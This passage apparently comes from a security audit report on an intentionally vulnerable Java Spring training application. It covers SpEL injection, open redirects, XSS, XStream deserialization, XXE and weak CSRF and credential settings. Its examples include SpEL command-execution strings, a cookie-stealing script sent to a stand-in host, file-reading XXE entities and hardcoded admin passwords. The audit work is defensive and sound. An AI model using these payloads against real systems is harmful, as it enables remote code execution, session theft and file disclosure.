- **Explanation**: The raw, unauthenticated request parameter `value` is parsed and evaluated directly with `SpelExpressionParser` using the default (powerful) evaluation context. An attacker sends a request such as `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec("calc")` (or `new java.lang.ProcessBuilder(...)`) to execute arbitrary operating-system commands on the server, resulting in full remote code execution. Class references via `T()`, constructor invocation, and method calls are all permitted because no restricted `EvaluationContext` is supplied.

### [CRITICAL] SpEL Template Injection leading to Remote Code Execution (vuln2)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: Although a `TemplateParserContext` is used, the user-controlled `value` is parsed as a template and evaluated against a `StandardEvaluationContext`, which grants full SpEL capabilities (type references, constructors, method invocation). An attacker sends `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec('calc')}` to achieve arbitrary command execution on the host. The explicit use of `StandardEvaluationContext` (the unrestricted default) confirms the dangerous evaluation mode.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via Spring view name concatenation
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The attacker-controlled `url` parameter is concatenated directly into the Spring redirect view name with no validation. A request such as `/urlRedirect/redirect?url=https://evil.example.com` causes the server to issue a redirect to the attacker's domain. This enables phishing campaigns that abuse the trusted application's domain (e.g., `https://trusted.com/urlRedirect/redirect?url=...` in emails), token/fragment theft after OAuth flows that return to this endpoint, and open-redirect-based SSRF pivoting if any automated clients follow redirects. Note that `//evil.com` and `https://evil.com` both work since Spring treats a value containing `://` or starting with `//` as an absolute URL.

### [HIGH] Open redirect via attacker-controlled `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The raw request parameter is placed into the `Location` header with no scheme/host validation. Any external URL supplied by the attacker becomes the redirect target with a 301 (permanently moved) status, which is additionally cached by browsers and intermediaries, amplifying the phishing impact of a single poisoned URL. As with the other endpoints, `//evil.com` protocol-relative URLs are followed against an attacker-controlled host.

### [HIGH] Open redirect via `sendRedirect` with unvalidated input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `HttpServletResponse.sendRedirect` is called with a fully attacker-controlled string. Passing an absolute URL such as `https://evil.example.com` makes the server emit `Location: https://evil.example.com`, redirecting any victim who clicks the crafted link to an attacker-controlled site. Classic exploitation scenarios include phishing using the legitimate domain, stealing OAuth authorization codes/redirect fragments, and luring victims to malicious pages that exploit browser vulnerabilities.

### [MEDIUM] Server-side forward to arbitrary attacker-controlled path (access-control bypass)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-552
- **Evidence**:
```
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
```
- **Explanation**: Although the comment claims this is safe because it cannot jump to other URLs, `RequestDispatcher.forward` with a fully attacker-controlled path allows forwarding to any internal resource. Because a forward is performed inside the container, servlet filters (e.g., Spring Security authentication/authorization filters) that guard the target resource are bypassed, letting an unauthenticated user reach protected endpoints or restricted content (e.g., `/urlRedirect/forward?url=/admin/...` or `/WEB-INF/...` resources that are otherwise unreachable via direct requests). This is a server-side access-control bypass, not merely a path-redirect issue.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS — user input returned unencoded in HTTP response
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is returned verbatim in the response body with no HTML encoding. A `@ResponseBody` String from a Spring `@Controller` is rendered as `text/html`, so an attacker can craft a URL such as `/xss/reflect?xss=<script>document.location='//evil.com/?c='+document.cookie</script>` and get script execution in the victim's browser when the link is opened. Impact includes session/cookie theft, credential harvesting, and defacement/phishing via DOM manipulation.

### [HIGH] Stored XSS — attacker-controlled parameter written into cookie and reflected later
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-46` (store) and `57-59` (show)
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
```
```
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: Step 1 stores the raw, unsanitized `xss` parameter in the `xss` cookie; step 2 reflects the cookie value back into the HTML response without encoding. An attacker can poison the victim's `xss` cookie (e.g., by tricking the victim into visiting `/xss/stored/store?xss=<script>...</script>` or setting the cookie cross-subdomain) so that arbitrary JavaScript executes whenever the victim later visits `/xss/stored/show`. Since the payload persists in the cookie, this behaves as a stored XSS: the malicious script fires on every subsequent visit until the cookie expires, enabling persistent session hijacking or keylogging.

Note: the `/xss/safe` endpoint correctly HTML-encodes input and is not vulnerable.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] XStream deserialization of untrusted XML with AnyTypePermission leading to RCE
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, which disables XStream's type security framework entirely and allows instantiation of arbitrary classes from the XML. An attacker can supply a crafted XML payload abusing known XStream gadget chains (e.g., `ProcessBuilder`, `EventHandler`, imageio/JNDI gadgets depending on the classpath) to achieve remote code execution on the server. Because the permission is explicitly set to ANY, this is exploitable regardless of the library version (the comment on line 28 confirms it affects all XStream versions). Impact is full server compromise. To remediate, remove `AnyTypePermission.ANY` and use XStream's secure framework (e.g., `xstream.addPermission(NoTypePermission.NONE)` followed by explicit allowlisting of only the required types such as `org.joychou.dao.User`).

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader (unhardened SAX parser parsing user-supplied XML)
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The endpoint `/xxe/xmlReader/vuln` parses attacker-controlled POST body with a default `XMLReader` that has external entity resolution enabled. An attacker can submit a DTD defining external entities (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or `http://` URLs) to read local files, perform SSRF against internal services, or cause DoS via billion-laughs entity expansion.

### [HIGH] XXE in JDOM SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The `/xxe/SAXBuilder/vuln` endpoint parses attacker-controlled XML with a `SAXBuilder` created without disabling external entities or DOCTYPE declarations. Exploitable for local file read, SSRF, and entity-expansion DoS.

### [HIGH] XXE in dom4j SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The `/xxe/SAXReader/vuln` endpoint parses untrusted XML with a default `SAXReader`, which resolves external entities. Attackers can read files, trigger internal network requests (SSRF), or DoS via recursive entities.

### [HIGH] XXE in JAXP SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `/xxe/SAXParser/vuln` endpoint parses user XML with a factory that does not disable DOCTYPE/external entities. Attacker-supplied external entities allow file disclosure, SSRF, and entity-expansion DoS.

### [HIGH] XXE in Apache Commons Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The `/xxe/Digester/vuln` endpoint parses attacker-controlled XML with a default `Digester` (which wraps an unhardened SAX parser). External entities can be used to read local files, make SSRF requests, or cause DoS.

### [HIGH] XXE in DocumentBuilder with response reflected to client
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: The `/xxe/DocumentBuilder/vuln` endpoint parses raw request bytes with an unhardened `DocumentBuilderFactory` and returns parsed node text content directly in the HTTP response. This makes a non-blind, directly exploitable XXE: an attacker sends a payload with an external entity (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` referenced in a node) and the file content is echoed back in the response. Additionally, `return e.toString()` on line 259 leaks exception details (including possibly resolved entity data) to the client.

### [HIGH] XXE via XInclude support
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `/xxe/DocumentBuilder/xinclude/vuln` endpoint explicitly enables XInclude without any entity hardening. An attacker can use `<xi:include href="file:///etc/passwd" parse="text"/>` to read local files or reference internal `http://` URLs (SSRF); the included content is logged via `response()` and, in the vuln variant, can be extracted/blind-exfiltrated through out-of-band channels.

### [HIGH] XXE in XMLReader obtained from SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `/xxe/XMLReader/vuln` endpoint obtains an `XMLReader` from an unhardened `SAXParserFactory` and parses attacker-controlled XML without disabling external entities. Exploitable for local file read, SSRF, and billion-laughs DoS.

### [HIGH] XXE in dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:391-392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: The `/xxe/DocumentHelper/vuln` endpoint parses attacker-controlled XML via `DocumentHelper.parseText`, which uses a SAXReader with external entity resolution enabled (dom4j versions prior to 2.1.1). An attacker can read local files, perform SSRF, or trigger entity-expansion DoS. As the code comment itself notes, this requires a vulnerable dom4j dependency (< 2.1.1), which also constitutes a vulnerable-dependency issue (CWE-1104).

### [HIGH] XXE in Spring Data XML Beam projection (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-428`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: The `/xxe/xmlbeam/vuln` endpoint binds the XML request body to a `@ProjectedPayload` projection interface. With vulnerable versions of spring-data-commons / xmlbeam (CVE-2018-1259), the underlying XML parser does not disable external entities, allowing an attacker to read arbitrary local files via an external entity (the resolved value is reflected back via `getUserName()` in the response, making exploitation trivial and non-blind), or perform SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection in OOXML (xlsx) upload parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint `/ooxml/readxlsx` accepts an attacker-controlled multipart file and passes its raw stream directly to `XSSFWorkbook`, which internally unmarshals the OOXML package XML parts (e.g. `[Content_Types].xml`, `.rels`, sheet XML) with an XML parser that has external entity resolution enabled (POI ≤ 3.14 is vulnerable; safe parsing only in 3.15+, and the class's own javadoc documents this). An attacker uploads a maliciously crafted `.xlsx` whose embedded XML declares an external entity (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL). The parser resolves the entity during package parsing, enabling:
  - **Local file disclosure / SSRF**: contents of internal files or internal network responses can be exfiltrated, e.g. by embedding the entity in a cell value, which is then returned to the attacker in the response body built at lines 53–73 (`sbResult` is echoed back by the `@ResponseBody` handler).
  - **DoS**: expansion of recursive internal entities ("billion laughs") against the server.

Impact is direct, unauthenticated (no auth checks in the controller) disclosure of server-local files or internal network resources. Fix: upgrade poi-ooxml to ≥ 3.15 as noted in the comment, and/or disable external entity resolution via `XMLHelper`/`SecureProcess` factory settings and restrict allowed uploads.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) injection via malicious xlsx upload parsed by xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: xlsx-streamer versions below 2.1.0 parse the XML parts of an OOXML package (e.g., `xl/workbook.xml`) without disabling external entities, so the parser resolves external entities and XXE parameters. An attacker uploads a crafted `.xlsx` file containing an entity such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` (or an HTTP/FTP external DTD) to `POST /xlsx-streamer/readxlsx`. Depending on how the parser exposes the data, this allows arbitrary local file read, internal SSRF, and in some configurations denial of service via entity expansion ("billion laughs"). The class comment itself confirms the vulnerable usage and the fix (upgrade xlsx-streamer to >= 2.1.0).

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The `admin` and `joychou` account passwords are hardcoded in the source in plaintext, without any `PasswordEncoder`. Anyone with access to the source code or the compiled artifact (JAR/WAR — strings are recoverable from the class files) obtains valid `ADMIN` credentials, granting full application access. Passwords should be stored as bcrypt/argon2 hashes loaded from external configuration or a secrets manager, e.g. `.password(passwordEncoder().encode(...))` with `DelegatingPasswordEncoder` (`{bcrypt}...`).

### [HIGH] CSRF protection disabled by default (fail-open CSRF configuration)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32, 53-55`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The `csrfRequestMatcher` returns `false` (no CSRF verification) unless the `joychou.security.csrf.enabled` property is explicitly set to `true`, and the field default is `false`. If the property is missing, misconfigured, or a config profile sets it off, CSRF protection is silently disabled for all state-changing requests (POST by default per `csrfMethod`). An attacker can then craft a cross-site request (e.g., auto-submitting a form) to perform authenticated actions on behalf of a logged-in victim — password/session changes, data modification, admin actions — since Spring Security's CSRF token validation is fully bypassed. A security control like this should fail closed (default `true`) or have no runtime kill-switch at all.

### [MEDIUM] CSRF token repository cookie issued without host/secure hardening combined with method-limited CSRF matching
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:42-56, 68`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.method}")
private String[] csrfMethod = {"POST"};
...
return allowedMethods.contains(request.getMethod());
```
- **Explanation**: CSRF protection is only enforced for the HTTP methods listed in `csrfMethod` (only `POST` here). Any state-changing endpoint exposed via `GET`, `PUT`, `DELETE`, or `PATCH` (e.g., `/user/delete?id=1`, `/cors/sec/httpCors` allows cross-origin `GET` with credentials from whitelisted origins) bypasses CSRF token validation entirely. Combined with the CORS configuration that permits credentialed (`setAllowCredentials(true)`) cross-origin `GET` requests, an attacker hosting content on `test.joychou.me` (or after any subdomain takeover/compromise of an allowlisted origin, e.g. `joychou.org`) can issue credentialed GET-based state-changing requests without a CSRF token. CSRF enforcement must cover all non-safe methods (POST/PUT/DELETE/PATCH) rather than a configurable whitelist that defaults to POST only.

## src/main/resources/logback-online.xml

_No vulnerabilities found._

Note: `<jmxConfigurator/>` registers Logback management MBeans in the platform MBean server, which is only a concern if a remote JMX connector is exposed — that exposure is not evidenced in this file, so it does not meet the bar of a real, exploitable vulnerability.
